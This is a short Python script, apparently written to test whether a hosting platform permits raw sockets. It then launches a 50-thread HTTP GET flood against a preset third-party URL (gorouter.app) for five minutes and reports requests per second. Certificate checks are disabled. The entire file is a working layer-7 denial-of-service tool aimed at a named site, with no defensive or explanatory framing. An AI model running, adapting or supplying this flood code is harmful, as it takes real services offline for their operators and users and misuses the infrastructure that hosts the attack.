import socket, sys, os, time, threading
import http.client, ssl, urllib.parse

TARGET = os.environ.get('TARGET_URL', 'https://gorouter.app')
THREADS = int(os.environ.get('THREADS', '50'))
DURATION = int(os.environ.get('DURATION', '300'))

print(f'=== RENDER NETWORK TEST ===')
print(f'Target: {TARGET}')
print(f'Threads: {THREADS}')
print(f'Duration: {DURATION}s')

# Test 1: Raw socket check
print('\n--- RAW SOCKET TEST ---')
for proto in ['UDP', 'TCP', 'ICMP']:
    try:
        p = {'UDP': socket.IPPROTO_UDP, 'TCP': socket.IPPROTO_TCP, 'ICMP': socket.IPPROTO_ICMP}[proto]
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, p)
        print(f'  {proto} raw socket: ALLOWED!')
        s.close()
    except Exception as e:
        print(f'  {proto} raw socket: BLOCKED ({e})')

# Test 2: HTTP flood (L7)
print('\n--- HTTP FLOOD TEST ---')
parsed = urllib.parse.urlparse(TARGET)
host = parsed.hostname
port = parsed.port or (443 if parsed.scheme == 'https' else 80)
use_ssl = parsed.scheme == 'https'

stats = {'ok': 0, 'err': 0, 'start': time.time()}

def flood_worker():
    while time.time() - stats['start'] < DURATION:
        try:
            if use_ssl:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                conn = http.client.HTTPSConnection(host, port, timeout=10, context=ctx)
            else:
                conn = http.client.HTTPConnection(host, port, timeout=10)
            conn.request('GET', '/')
            r = conn.getresponse()
            r.read()
            stats['ok'] += 1
            conn.close()
        except:
            stats['err'] += 1

threads = []
for i in range(THREADS):
    t = threading.Thread(target=flood_worker, daemon=True)
    t.start()
    threads.append(t)

print(f'  {THREADS} threads started, running for {DURATION}s...')
while time.time() - stats['start'] < DURATION:
    elapsed = int(time.time() - stats['start'])
    total = stats['ok'] + stats['err']
    rps = total / max(elapsed, 1)
    print(f'  [t={elapsed}s] ok={stats["ok"]} err={stats["err"]} rps={rps:.0f}')
    time.sleep(5)

total = stats['ok'] + stats['err']
elapsed = time.time() - stats['start']
print(f'\n=== FINAL ===')
print(f'  Total: {total} requests in {elapsed:.0f}s')
print(f'  OK: {stats["ok"]}  ERR: {stats["err"]}')
print(f'  RPS: {total/elapsed:.0f}')